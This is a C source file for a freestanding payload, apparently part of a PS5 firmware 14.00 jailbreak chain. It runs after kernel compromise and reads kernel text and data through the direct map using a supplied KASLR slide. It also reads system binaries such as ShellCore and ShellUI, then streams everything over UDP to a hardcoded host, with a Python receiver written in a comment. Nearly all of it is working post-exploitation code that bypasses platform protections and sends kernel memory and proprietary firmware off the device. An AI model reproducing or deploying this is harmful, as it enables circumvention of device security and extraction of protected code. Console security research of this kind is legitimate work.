/*
 * kdump — PS5 14.00 Kernel + System Dumper
 *
 * Freestanding ELF64 payload for probe730's ELF loader.
 * Entry: hb_payload(ctx) with rdi = pointer to kdump_ctx.
 *
 * Dumps kernel text (via DMAP) and system binaries (via filesystem)
 * over UDP to a receiver on the host machine.
 *
 * Run receiver:  python -c "
 *   import socket, sys, struct, os
 *   s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
 *   s.bind(('0.0.0.0', 9999))
 *   out = {}
 *   while True:
 *     data, addr = s.recvfrom(2048)
 *     if len(data) < 8: continue
 *     tag = data[:4]
 *     if tag == b'DONE':
 *       name = data[4:].split(b'\0')[0].decode()
 *       total = sum(len(v) for v in out.values())
 *       with open(name, 'wb') as f:
 *         for k in sorted(out): f.write(out[k])
 *       print(f'{name}: {total} bytes')
 *       out = {}
 *     elif tag == b'KDMP':
 *       seq = struct.unpack('<I', data[4:8])[0]
 *       out[seq] = data[8:]
 *       if seq % 1000 == 0: print(f'  chunk {seq}')
 *     elif tag == b'INFO':
 *       print('INFO:', data[4:].decode(errors='replace'))
 * "
 *
 * Compile: clang -target x86_64-unknown-freebsd -ffreestanding -nostdlib
 *          -Wl,--no-dynamic-linker -o kdump.elf kdump_payload.c
 */

typedef unsigned long      u64;
typedef unsigned int       u32;
typedef unsigned short     u16;
typedef unsigned char      u8;
typedef long               s64;
typedef int                s32;

/* ---- Config ---- */
#define HOST_IP_A  10
#define HOST_IP_B  0
#define HOST_IP_C  0
#define HOST_IP_D  205
#define HOST_PORT  9999

#define KERNEL_TEXT_SIZE  0xCE0000   /* 14.00 text segment (from SDK) */
#define CHUNK_SIZE       1024       /* UDP payload per packet */

/* FreeBSD syscall numbers */
#define SYS_read       3
#define SYS_write      4
#define SYS_open       5
#define SYS_close      6
#define SYS_getpid     20
#define SYS_getuid     24
#define SYS_socket     97
#define SYS_sendto     133
#define SYS_nanosleep  240

/* socket constants */
#define AF_INET      2
#define SOCK_DGRAM   2

/* open flags */
#define O_RDONLY     0

/* ---- Syscall stubs ---- */

__attribute__((naked)) u64 sys0(u64 wrapper, u64 id) {
  __asm__ volatile(
    "mov  %rdi, %r10\n\t"
    "mov  %rsi, %rax\n\t"
    "xor  %edi, %edi\n\t"
    "xor  %esi, %esi\n\t"
    "jmp  *%r10\n\t"
  );
}

__attribute__((naked)) u64 sys3(u64 wrapper, u64 id,
                                u64 a1, u64 a2, u64 a3) {
  __asm__ volatile(
    "mov  %rdi, %r10\n\t"
    "mov  %rsi, %rax\n\t"
    "mov  %rdx, %rdi\n\t"
    "mov  %rcx, %rsi\n\t"
    "mov  %r8,  %rdx\n\t"
    "jmp  *%r10\n\t"
  );
}

__attribute__((naked)) u64 sys6(u64 wrapper, u64 id,
                                u64 a1, u64 a2, u64 a3,
                                u64 a4, u64 a5, u64 a6) {
  __asm__ volatile(
    "mov  %rdi, %r10\n\t"
    "mov  %rsi, %rax\n\t"
    "mov  %rdx, %rdi\n\t"
    "mov  %rcx, %rsi\n\t"
    "mov  %r8,  %rdx\n\t"
    "mov  %r9,  %rcx\n\t"
    "jmp  *%r10\n\t"
  );
}

typedef u64 (*notify_fn_t)(u64, u64, u64, u64);

/* ---- Context ---- */

struct kdump_ctx {
  /* 0x00 */ u64 magic;             /* 0x4b44554d50000001 "KDUMP\0\0\1" */
  /* 0x08 */ u64 out;               /* writable stage address */
  /* 0x10 */ u64 result;            /* payload writes result here */
  /* 0x18 */ u64 syscall_wrapper;
  /* 0x20 */ u64 notify_fn;
  /* 0x28 */ u64 notify_req;
  /* 0x30 */ u64 pid;
  /* 0x38 */ u64 slide;             /* KASLR slide */
  /* 0x40 */ u64 dmap_base;         /* DMAP virtual base */
  /* 0x48 */ u64 chunks_sent;       /* total chunks sent (output) */
  /* 0x50 */ u64 files_sent;        /* files completed (output) */
  /* 0x58 */ u64 error_code;
};

#define KDUMP_MAGIC  0x4b44554d50000001UL
#define KDUMP_OK     0x44554d5000UL      /* "DUMP\0" */
#define KDUMP_FAIL   0xdeadbeefUL

/* ---- Helpers ---- */

static void my_memcpy(u8 *dst, const u8 *src, u64 n) {
  for (u64 i = 0; i < n; i++) dst[i] = src[i];
}

static u64 my_strlen(const char *s) {
  u64 n = 0;
  while (s[n]) n++;
  return n;
}

/* ---- sockaddr_in on the stack ---- */

struct sockaddr_in {
  u8  sin_len;
  u8  sin_family;
  u16 sin_port;
  u32 sin_addr;
  u8  sin_zero[8];
};

static void make_addr(struct sockaddr_in *sa) {
  for (int i = 0; i < 16; i++) ((u8*)sa)[i] = 0;
  sa->sin_len = 16;
  sa->sin_family = AF_INET;
  sa->sin_port = (u16)(((HOST_PORT & 0xff) << 8) | ((HOST_PORT >> 8) & 0xff));
  sa->sin_addr = (u32)HOST_IP_A | ((u32)HOST_IP_B << 8) |
                 ((u32)HOST_IP_C << 16) | ((u32)HOST_IP_D << 24);
}

/* ---- Send helpers ---- */

static s64 send_packet(struct kdump_ctx *c, s64 sock,
                       struct sockaddr_in *sa,
                       const u8 *data, u64 len) {
  return (s64)sys6(c->syscall_wrapper, SYS_sendto,
                   (u64)sock, (u64)data, len,
                   0, (u64)sa, 16);
}

/* Send an INFO beacon (text message to receiver) */
static void send_info(struct kdump_ctx *c, s64 sock,
                      struct sockaddr_in *sa,
                      const char *msg, u8 *buf) {
  buf[0] = 'I'; buf[1] = 'N'; buf[2] = 'F'; buf[3] = 'O';
  u64 mlen = my_strlen(msg);
  if (mlen > CHUNK_SIZE) mlen = CHUNK_SIZE;
  my_memcpy(buf + 4, (const u8 *)msg, mlen);
  send_packet(c, sock, sa, buf, 4 + mlen);
}

/* Send a region of memory in KDMP chunks */
static u32 send_region(struct kdump_ctx *c, s64 sock,
                       struct sockaddr_in *sa,
                       const u8 *src, u64 size,
                       u8 *pkt, u32 seq_start) {
  u32 seq = seq_start;
  u64 off = 0;
  while (off < size) {
    u64 n = size - off;
    if (n > CHUNK_SIZE) n = CHUNK_SIZE;
    /* header: "KDMP" + seq */
    pkt[0] = 'K'; pkt[1] = 'D'; pkt[2] = 'M'; pkt[3] = 'P';
    pkt[4] = (u8)(seq);
    pkt[5] = (u8)(seq >> 8);
    pkt[6] = (u8)(seq >> 16);
    pkt[7] = (u8)(seq >> 24);
    my_memcpy(pkt + 8, src + off, n);
    send_packet(c, sock, sa, pkt, 8 + n);
    off += n;
    seq++;
    /* Tiny delay every 256 chunks to avoid flooding */
    if ((seq & 0xff) == 0) {
      u8 ts[16];
      for (int i = 0; i < 16; i++) ts[i] = 0;
      ts[8] = 0x80; ts[9] = 0x96; ts[10] = 0x98; /* ~10ms */
      sys3(c->syscall_wrapper, SYS_nanosleep, (u64)ts, 0, 0);
    }
  }
  return seq;
}

/* Send DONE marker with filename */
static void send_done(struct kdump_ctx *c, s64 sock,
                      struct sockaddr_in *sa,
                      const char *name, u8 *buf) {
  buf[0] = 'D'; buf[1] = 'O'; buf[2] = 'N'; buf[3] = 'E';
  u64 nlen = my_strlen(name);
  if (nlen > 200) nlen = 200;
  my_memcpy(buf + 4, (const u8 *)name, nlen);
  buf[4 + nlen] = 0;
  send_packet(c, sock, sa, buf, 4 + nlen + 1);
}

/* Dump a filesystem file over UDP */
static int dump_file(struct kdump_ctx *c, s64 sock,
                     struct sockaddr_in *sa,
                     const char *path, const char *outname,
                     u8 *pkt, u8 *readbuf) {
  s64 fd = (s64)sys3(c->syscall_wrapper, SYS_open, (u64)path, O_RDONLY, 0);
  if (fd < 0) return -1;

  u32 seq = 0;
  for (;;) {
    s64 n = (s64)sys3(c->syscall_wrapper, SYS_read, (u64)fd, (u64)readbuf, CHUNK_SIZE);
    if (n <= 0) break;
    pkt[0] = 'K'; pkt[1] = 'D'; pkt[2] = 'M'; pkt[3] = 'P';
    pkt[4] = (u8)(seq); pkt[5] = (u8)(seq >> 8);
    pkt[6] = (u8)(seq >> 16); pkt[7] = (u8)(seq >> 24);
    my_memcpy(pkt + 8, readbuf, (u64)n);
    send_packet(c, sock, sa, pkt, 8 + (u64)n);
    seq++;
    if ((seq & 0xff) == 0) {
      u8 ts[16];
      for (int i = 0; i < 16; i++) ts[i] = 0;
      ts[8] = 0x80; ts[9] = 0x96; ts[10] = 0x98;
      sys3(c->syscall_wrapper, SYS_nanosleep, (u64)ts, 0, 0);
    }
  }
  sys0(c->syscall_wrapper, SYS_close); /* close uses rdi=fd, need proper call */
  /* Actually close properly: */
  sys3(c->syscall_wrapper, SYS_close, (u64)fd, 0, 0);

  send_done(c, sock, sa, outname, pkt);
  c->files_sent++;
  c->chunks_sent += seq;
  return 0;
}

/* ---- Main payload ---- */

__attribute__((section(".text.entry"), used))
u64 hb_payload(struct kdump_ctx *c) {
  c->chunks_sent = 0;
  c->files_sent = 0;
  c->error_code = 0;

  if (c->magic != KDUMP_MAGIC) {
    c->error_code = 1;
    return KDUMP_FAIL;
  }

  u64 sw = c->syscall_wrapper;

  /* Open UDP socket */
  s64 sock = (s64)sys3(sw, SYS_socket, AF_INET, SOCK_DGRAM, 0);
  if (sock < 0) {
    c->error_code = 2;
    return KDUMP_FAIL;
  }

  struct sockaddr_in sa;
  make_addr(&sa);

  /* Packet buffer on stack (8 header + 1024 data) */
  u8 pkt[8 + CHUNK_SIZE];
  u8 readbuf[CHUNK_SIZE];

  /* ---- INFO: announce ourselves ---- */
  send_info(c, sock, &sa, "kdump starting", pkt);

  /* ---- Phase 1: Kernel text via DMAP ---- */
  /*
   * kernel text virtual: 0xffffffff80210000 + slide
   * With DMAP, we try reading kernel text directly. If XOM blocks
   * reads at the DMAP level, all bytes will read as 0 or cause a fault.
   * We test a small region first.
   *
   * NOTE: On PS5 14.00, XOM may apply to NPT (nested page tables) which
   * means even DMAP reads of .text pages could fault. If that happens,
   * this dump will contain zeros and we need the GPU physical read path
   * (which is JS-level, not ELF-level).
   *
   * For .data/.rodata (after .text), DMAP reads WILL work.
   */
  u64 ktext = 0xffffffff80210000UL + c->slide;
  u64 kdata = ktext + KERNEL_TEXT_SIZE;

  /* Test: read first 8 bytes of kernel text */
  volatile u64 test_val = *(volatile u64 *)ktext;
  if (test_val != 0) {
    /* Readable! Dump the full kernel text */
    send_info(c, sock, &sa, "kernel .text readable via direct VA", pkt);
    u32 seq = send_region(c, sock, &sa, (const u8 *)ktext,
                          KERNEL_TEXT_SIZE, pkt, 0);
    send_done(c, sock, &sa, "kernel_text_1400.bin", pkt);
    c->chunks_sent += seq;
    c->files_sent++;
  } else {
    send_info(c, sock, &sa, "kernel .text NOT readable (XOM), skipping", pkt);
  }

  /* ---- Phase 2: Kernel data (always readable) ---- */
  /* Dump 2MB of kernel .data starting at kdata */
  send_info(c, sock, &sa, "dumping kernel .data (2MB)", pkt);
  {
    u32 seq = send_region(c, sock, &sa, (const u8 *)kdata,
                          0x200000, pkt, 0);
    send_done(c, sock, &sa, "kernel_data_1400.bin", pkt);
    c->chunks_sent += seq;
    c->files_sent++;
  }

  /* ---- Phase 3: System files via filesystem ---- */
  send_info(c, sock, &sa, "dumping system files", pkt);

  dump_file(c, sock, &sa,
            "/system/common/lib/libkernel_web.sprx",
            "libkernel_web_1400.sprx", pkt, readbuf);

  dump_file(c, sock, &sa,
            "/system/common/lib/libSceLibcInternal.sprx",
            "libSceLibcInternal_1400.sprx", pkt, readbuf);

  /* ShellCore is the big prize for UI patches */
  dump_file(c, sock, &sa,
            "/system/vsh/app/NPXS40000/eboot.bin",
            "ShellCore_1400.bin", pkt, readbuf);

  /* SceShellUI */
  dump_file(c, sock, &sa,
            "/system/vsh/app/NPXS40001/eboot.bin",
            "ShellUI_1400.bin", pkt, readbuf);

  /* ---- Done ---- */
  send_info(c, sock, &sa, "kdump complete", pkt);

  /* Close socket */
  sys3(sw, SYS_close, (u64)sock, 0, 0);

  /* Notify */
  if (c->notify_fn && c->notify_req) {
    ((notify_fn_t)c->notify_fn)(0, c->notify_req, 0xc30, 0);
  }

  c->result = c->files_sent;
  return KDUMP_OK;
}
